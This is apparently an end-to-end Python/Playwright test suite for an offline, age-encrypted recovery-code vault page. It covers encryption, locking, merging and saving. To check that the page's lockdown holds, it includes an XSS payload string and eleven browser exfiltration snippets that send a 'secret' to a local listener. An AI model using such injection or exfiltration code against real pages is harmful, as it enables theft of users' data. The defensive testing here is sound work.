"""End-to-end checks for dist/rekoveri.html.

Needs: python3, `pip install playwright pexpect`, Chrome, and the `age` program.
Run:   python3 tests/test_vault.py [path to Chrome]
"""
import functools, http.server, os, re, shutil, socket, sys, tempfile, threading
from pathlib import Path
import pexpect
from playwright.sync_api import sync_playwright

PAGE = Path(__file__).resolve().parent.parent / "dist" / "rekoveri.html"
CHROME = sys.argv[1] if len(sys.argv) > 1 else shutil.which("google-chrome") or shutil.which("chromium")
CLI_PASS = "correct horse battery staple test phrase"
TMP = Path(tempfile.mkdtemp())
failed = 0
arrived = []


def listen(sock):
    while True:
        c, _ = sock.accept()
        c.settimeout(1)
        try:
            arrived.append(c.recv(500))
            c.sendall(b"HTTP/1.1 200 OK\r\nAccess-Control-Allow-Origin: *\r\nContent-Length: 0\r\nConnection: close\r\n\r\n")
        except OSError:
            pass
        c.close()


server = socket.create_server(("127.0.0.1", 0))
PORT = server.getsockname()[1]
threading.Thread(target=listen, args=(server,), daemon=True).start()


def check(name, ok, extra=""):
    global failed
    failed += not ok
    print(("ok    " if ok else "FAIL  ") + name, extra if not ok else "")


def age(args, answers):
    c = pexpect.spawn("age", args, encoding="utf-8", timeout=60)
    for a in answers:
        c.expect("assphrase")
        c.sendline(a)
        c.expect(r"\n")
    c.expect(pexpect.EOF)
    c.close()
    return c.exitstatus, c.before


with sync_playwright() as p:
    browser = p.chromium.launch(executable_path=CHROME, args=[] if os.geteuid() else ["--no-sandbox"])
    ctx = browser.new_context(viewport={"width": 1100, "height": 900}, accept_downloads=True)
    # Most checks run as Safari and Firefox do, without saving back to the opened file.
    ctx.add_init_script("delete window.showOpenFilePicker; delete window.showSaveFilePicker;")
    pg = ctx.new_page()
    errors, requests = [], []
    pg.on("pageerror", lambda e: errors.append(str(e)))
    pg.on("console", lambda m: m.type == "error" and errors.append(m.text))
    pg.on("request", lambda r: requests.append(r.url))
    pg.on("dialog", lambda d: d.accept())

    def names():
        return pg.locator(".side-item .name").all_inner_texts()

    def add(name, body, click=True):
        if click: pg.click("#btn-add")
        pg.fill(".entry-form input", name)
        pg.fill(".entry-form textarea", body)
        pg.click(".entry-form button[type=submit]")

    def unlock(path, phrase):
        pg.set_input_files("#file-input", str(path))
        pg.fill("#unlock-pass", phrase)
        pg.click("#btn-unlock")

    def opened():
        pg.wait_for_selector("#view-vault:not([hidden])", timeout=60000)

    def save(target):
        with pg.expect_download(timeout=60000) as d:
            pg.click("#btn-setpass-save" if pg.is_visible("#setpass-form") else "#btn-save")
        d.value.save_as(target)
        return d.value.suggested_filename

    # ── opened straight from disk, offline ──
    ctx.set_offline(True)
    pg.goto(PAGE.as_uri())
    pg.wait_for_timeout(400)
    check("first screen is an empty entry", pg.is_visible(".entry-form") and pg.is_visible("#import") and not pg.is_visible("#btn-lock"))
    fonts = pg.evaluate("document.fonts.ready.then(() => [...document.fonts].filter(f => f.status === 'loaded').map(f => f.family.replaceAll('\"', '')))")
    check("embedded fonts load", {"Fraunces", "Figtree", "DM Mono"} <= set(fonts), fonts)
    check("embedded logo loads", pg.evaluate("document.getElementById('logo').naturalWidth > 0"))
    check("no errors on load", not errors, errors)
    pg.click("#btn-terminal"); pg.wait_for_timeout(1200)
    check("the terminal link opens the guide", pg.get_attribute("#tab-without", "aria-selected") == "true" and pg.evaluate("(r => r.top >= 0 && r.top < innerHeight)(document.getElementById('facts').getBoundingClientRect())"))

    # ── new vault, saved, opened by the age program ──
    add("GitHub", "aaa-111\nbbb-222", click=False)
    pg.click("#btn-save")
    phrase = pg.input_value("#setpass-phrase")
    check("six generated words", len(phrase.split("-")) >= 6 and len(phrase) > 20, phrase)
    pg.check("#setpass-stored")
    check("saves as recovery.age", save(TMP / "page.age") == "recovery.age")
    raw = (TMP / "page.age").read_text()
    check("saved file shows nothing readable", "GitHub" not in raw and "aaa-111" not in raw and raw.startswith("-----BEGIN AGE ENCRYPTED FILE-----"))
    rc, out = age(["-d", str(TMP / "page.age")], [phrase])
    check("the age program opens a page vault", rc == 0 and "## GitHub" in out and "bbb-222" in out, out)

    # ── locking forgets everything ──
    pg.click("#btn-lock")
    left = pg.evaluate("[...document.querySelectorAll('input:not([type=checkbox]),textarea')].filter(f => f.value).map(f => f.id)")
    check("lock clears the page", "aaa-111" not in pg.content() and phrase not in pg.content() and not left, left)
    unlock(TMP / "page.age", "wrong words here")
    pg.locator("#unlock-msg", has_text="Wrong").wait_for(timeout=60000)
    check("wrong passphrase is refused", pg.is_visible("#view-unlock"))
    pg.fill("#unlock-pass", phrase.replace("-", " ").upper() if phrase.count("-") == 5 else phrase)
    pg.click("#btn-unlock"); opened()
    check("spaces and capitals are forgiven", names() == ["GitHub"], names())

    # ── a damaged file is refused ──
    pg.click("#btn-lock")
    lines = raw.split("\n"); body = lines[6]
    lines[6] = ("A" if body[0] != "A" else "B") + body[1:]
    (TMP / "bad.age").write_text("\n".join(lines))
    unlock(TMP / "bad.age", phrase)
    pg.locator("#unlock-msg", has_text=re.compile("could not be opened|Wrong")).wait_for(timeout=60000)
    check("a changed file is refused", not pg.is_visible("#view-vault"))
    pg.click("#btn-unlock-back")

    # ── codes are half hidden until asked for ──
    add("Mask", "Recovery key: ABCD-EFGH-IJKL\n1234\nzz9-plural", click=False)
    drawn = lambda: pg.inner_html(".wrap") + pg.evaluate("[...document.querySelectorAll('input,textarea')].map(f => f.value).join()")
    codes = lambda: pg.locator("#detail .code").all_inner_texts()
    check("codes are half hidden", codes() == ["Recovery key: AB••••••", "••••••", "zz••••••"], codes())
    check("hidden codes are not in the page at all", not any(x in drawn() for x in ("EFGH", "1234", "plural")))
    pg.click("#btn-eye"); check("the eye shows them", codes()[2] == "zz9-plural", codes())
    pg.click("#btn-eye"); check("and hides them again", "plural" not in drawn())
    pg.evaluate("Object.defineProperty(navigator, 'clipboard', { value: { writeText: async (t) => { window.copied = t; } } })")
    pg.locator(".copy-btn").nth(0).click(); check("copying a hidden code copies all of it", pg.evaluate("window.copied") == "ABCD-EFGH-IJKL")
    pg.click("#btn-lock"); pg.click("#btn-lock-yes")

    # ── a vault made by the age program, and merging into it ──
    (TMP / "plain.txt").write_text("# header\n\n## GitHub\naaa-111\nold-999\n\n## Google\n4821 0937\n")
    rc, out = age(["-a", "-p", "-o", str(TMP / "cli.age"), str(TMP / "plain.txt")], [CLI_PASS, CLI_PASS])
    check("made a vault with the age program", rc == 0, out)
    add("github", "aaa-111\nnew-777", click=False)
    pg.click("#btn-add")
    pg.fill(".entry-form input", "Apple"); pg.fill(".entry-form textarea", "half-typed-1")
    unlock(TMP / "cli.age", CLI_PASS)
    check("says what will be merged", "2 new entries" in pg.inner_text("#unlock-merge"), pg.inner_text("#unlock-merge"))
    opened()
    check("merged by name", names() == ["GitHub", "Google", "Apple"], names())
    check("merge is unsaved until you save", pg.is_visible("#btn-save"))
    save(TMP / "merged.age")
    rc, out = age(["-d", str(TMP / "merged.age")], [CLI_PASS])
    check("merged file is complete, without duplicates", out.count("aaa-111") == 1 and all(x in out for x in ("old-999", "new-777", "4821 0937", "half-typed-1")), out)

    # ── it locks itself when idle, but never throws away unsaved work ──
    later = "(() => { const n = Date.now.bind(Date); Date.now = () => n() + 11 * 60000; document.dispatchEvent(new Event('visibilitychange')); Date.now = n; })()"
    pg.evaluate(later)
    check("locks after ten idle minutes", pg.is_visible("#import") and not names())
    add("Unsaved", "keep-me", click=False)
    pg.evaluate(later)
    check("does not lock over unsaved work", names() == ["Unsaved"], names())

    # ── the logo leads home, and nothing typed is lost without asking ──
    pg.click("#btn-lock"); pg.click("#btn-lock-yes")
    pg.fill(".entry-form input", "Typed"); pg.click("#btn-home")
    check("home keeps text typed on the first screen", pg.input_value(".entry-form input") == "Typed")
    unlock(TMP / "cli.age", CLI_PASS); pg.locator("#btn-lock").wait_for(timeout=60000)
    pg.click("#btn-save"); pg.wait_for_timeout(2500)
    pg.click("#btn-add"); pg.fill(".entry-form input", "Half"); pg.click("#btn-home")
    check("home keeps a half-typed entry", pg.input_value(".entry-form input") == "Half")
    pg.click("#btn-lock")
    check("locking asks before losing a half-typed entry", pg.is_visible("#lock-confirm"))
    pg.click("#btn-lock-no")
    check("keeping it open keeps the text", pg.input_value(".entry-form input") == "Half")
    pg.click(".entry-form button:has-text('Cancel')"); before = names()
    pg.set_viewport_size({"width": 390, "height": 844}); pg.wait_for_timeout(200)
    check("on a phone an open entry covers the list", not pg.is_visible("#side"))
    pg.click("#btn-home")
    check("home goes to the entries, without locking", names() == before and len(before) > 1 and pg.is_visible("#side") and pg.is_visible("#btn-lock"), names())
    pg.set_viewport_size({"width": 1100, "height": 900}); pg.click("#btn-lock")
    add("Unsaved", "keep-me", click=False)

    # ── stored text is never treated as markup ──
    pg.click("#btn-lock")
    check("locking asks before discarding", pg.is_visible("#lock-confirm"))
    pg.click("#btn-lock-yes")
    evil = '<img src=x onerror="window.pwned=1"><script>window.pwned=1</script>'
    add(evil, evil, click=False)
    pg.wait_for_timeout(200)
    check("entries cannot inject markup", pg.evaluate("window.pwned === undefined && !document.querySelector('#vault-main img, #vault-main script')"))

    # ── the browser enforces the lock-down, even against code already in the page ──
    # A local server that would answer anything records what actually arrives.
    ctx.set_offline(False)
    U = f"http://127.0.0.1:{PORT}/"
    attempts = {
        "fetch": f"fetch('{U}?secret').then(() => 1, () => 0)",
        "XHR": f"(() => {{ const x = new XMLHttpRequest(); x.open('GET', '{U}?secret'); x.send(); }})()",
        "beacon": f"navigator.sendBeacon('{U}?secret', 'x')",
        "WebSocket": f"(() => {{ try {{ new WebSocket('ws://127.0.0.1:{PORT}/?secret'); }} catch {{}} }})()",
        "EventSource": f"(() => {{ new EventSource('{U}?secret'); }})()",
        "image": f"(() => {{ new Image().src = '{U}?secret'; }})()",
        "script": f"(() => {{ const s = document.createElement('script'); try {{ s.src = '{U}?secret'; }} catch {{}} document.head.append(s); }})()",
        "stylesheet": f"(() => {{ const l = document.createElement('link'); l.rel = 'stylesheet'; l.href = '{U}?secret'; document.head.append(l); }})()",
        "prefetch": f"(() => {{ const l = document.createElement('link'); l.rel = 'prefetch'; l.href = '{U}?secret'; document.head.append(l); }})()",
        "frame": f"(() => {{ const f = document.createElement('iframe'); f.src = '{U}?secret'; document.body.append(f); }})()",
        "form": f"(() => {{ const f = document.createElement('form'); f.action = '{U}?secret'; f.method = 'post'; document.body.append(f); f.submit(); }})()",
    }
    for name, js in attempts.items():
        arrived.clear()
        q = ctx.new_page(); q.goto(PAGE.as_uri()); q.evaluate(js); q.wait_for_timeout(500); q.close()
        check(f"nothing gets out by {name}", not any(b"secret" in a for a in arrived), arrived)
    q = ctx.new_page(); q.goto(PAGE.as_uri())
    check("text cannot become markup", q.evaluate("(() => { try { document.body.innerHTML = '<b>x</b>'; return false; } catch { return true; } })()"))
    q.close()

    # ── and a normal session asks the network for nothing ──
    pg2 = ctx.new_page(); seen = []
    pg2.on("request", lambda r: seen.append(r.url))
    pg2.goto(PAGE.as_uri()); pg2.wait_for_timeout(1000)
    outside = [u for u in seen if not u.startswith(("data:", PAGE.as_uri()))]
    check("no outside requests", not outside, outside)

    # ── saving back into the opened file (Chrome and Edge) ──
    # Real browser file handles, from its private storage, stand in for the system file dialog.
    class Quiet(http.server.SimpleHTTPRequestHandler):
        def log_message(self, *a): pass
    web = http.server.ThreadingHTTPServer(("127.0.0.1", 0), functools.partial(Quiet, directory=str(PAGE.parent)))
    threading.Thread(target=web.serve_forever, daemon=True).start()
    ctx2 = browser.new_context(accept_downloads=True)
    ctx2.add_init_script("""
      const pick = async () => (await navigator.storage.getDirectory()).getFileHandle('my.age', { create: true });
      window.showOpenFilePicker = async () => [await pick()];
      window.showSaveFilePicker = async () => { if (window.cancelSave) throw new DOMException('x', 'AbortError'); return pick(); };
      window.disk = async () => (await (await pick()).getFile()).text();
      window.overwrite = async (t) => { const w = await (await pick()).createWritable(); await w.write(t); await w.close(); };
    """)
    pg = ctx2.new_page(); errors.clear(); downloads = []
    pg.on("pageerror", lambda e: errors.append(str(e)))
    pg.on("download", lambda d: downloads.append(d))
    pg.on("dialog", lambda d: d.accept())
    said = lambda text: pg.locator("#save-msg", has_text=text).wait_for(timeout=60000)
    pg.goto(f"http://127.0.0.1:{web.server_port}/{PAGE.name}")
    add("GitHub", "first-1", click=False)
    pg.click("#btn-save"); phrase = pg.input_value("#setpass-phrase"); pg.check("#setpass-stored")
    pg.evaluate("window.cancelSave = true"); pg.click("#btn-setpass-save"); said("Not saved yet")
    check("cancelling the save keeps the work", names() == ["GitHub"] and pg.is_visible("#btn-save"))
    pg.evaluate("window.cancelSave = false"); pg.click("#btn-save"); said("Saved to my.age")
    first = pg.evaluate("disk()")
    add("Google", "second-2"); pg.click("#btn-save"); pg.wait_for_timeout(200); said("Saved to my.age")
    second = pg.evaluate("disk()")
    check("saves into the same file, without downloads", first != second and not downloads and not pg.is_visible("#btn-save"))
    (TMP / "inplace.age").write_text(second)
    rc, out = age(["-d", str(TMP / "inplace.age")], [phrase])
    check("the age program opens it", rc == 0 and "first-1" in out and "second-2" in out, out)
    pg.click("#btn-lock"); pg.click("#btn-open"); pg.fill("#unlock-pass", phrase); pg.click("#btn-unlock"); opened()
    add("Apple", "third-3"); pg.click("#btn-save"); said("Saved to my.age")
    check("reopened, changed and saved in place", pg.evaluate("disk()") != second and not downloads)
    pg.evaluate("t => overwrite(t)", second)  # as if another device had synced a different version
    add("Extra", "fourth-4"); pg.click("#btn-save"); said("has changed since you opened it")
    check("never overwrites a file that changed elsewhere", pg.evaluate("disk()") == second and len(downloads) == 1 and pg.is_visible("#btn-save"))
    check("no errors while saving in place", not errors, errors)

    # ── .age files that are not vaults ──
    def seal(name, data):
        (TMP / "in").write_bytes(data)
        age(["-a", "-p", "-o", str(TMP / name), str(TMP / "in")], [CLI_PASS, CLI_PASS])
        return (TMP / name).read_text()

    def reopen(text):
        pg.goto(f"http://127.0.0.1:{web.server_port}/{PAGE.name}")
        pg.evaluate("t => overwrite(t)", text)
        pg.click("#btn-open"); pg.fill("#unlock-pass", CLI_PASS); pg.click("#btn-unlock")

    reopen(seal("photo.age", bytes(range(256)) * 20))
    pg.locator("#unlock-msg", has_text="something other than text").wait_for(timeout=60000)
    check("refuses files that are not text", not pg.is_visible("#view-vault"))
    note = seal("note.age", b"Dear diary,\n\n## Monday\nrain\n")
    reopen(note); opened(); said("was not made as a vault")
    add("New", "x-1"); pg.evaluate("window.cancelSave = true"); pg.click("#btn-save"); said("Not saved yet")
    check("never writes into a file that is not a vault", pg.evaluate("disk()") == note)

    # ── opened from the desktop, as the installed app does it ──
    pg3 = ctx2.new_page()
    pg3.add_init_script("""Object.defineProperty(window, 'launchQueue', { value: { setConsumer: async (f) =>
      f({ files: [await (await navigator.storage.getDirectory()).getFileHandle('my.age')] }) } });""")
    pg.evaluate("t => overwrite(t)", second)
    pg3.goto(f"http://127.0.0.1:{web.server_port}/{PAGE.name}")
    pg3.fill("#unlock-pass", phrase); pg3.click("#btn-unlock")
    pg3.locator(".side-item").first.wait_for(timeout=60000)
    check("a double-clicked vault opens with its entries", pg3.locator(".side-item .name").all_inner_texts() == ["GitHub", "Google"])
    pg3.click("#btn-add"); pg3.fill(".entry-form input", "Desk"); pg3.fill(".entry-form textarea", "d-1"); pg3.click(".entry-form button[type=submit]")
    pg3.click("#btn-save"); pg3.locator("#save-msg", has_text="Saved to my.age").wait_for(timeout=60000)
    check("and saves back into the same file", pg3.evaluate("disk()") != second)
    browser.close()

shutil.rmtree(TMP)
print("\nAll checks passed." if not failed else f"\n{failed} failed.")
sys.exit(bool(failed))
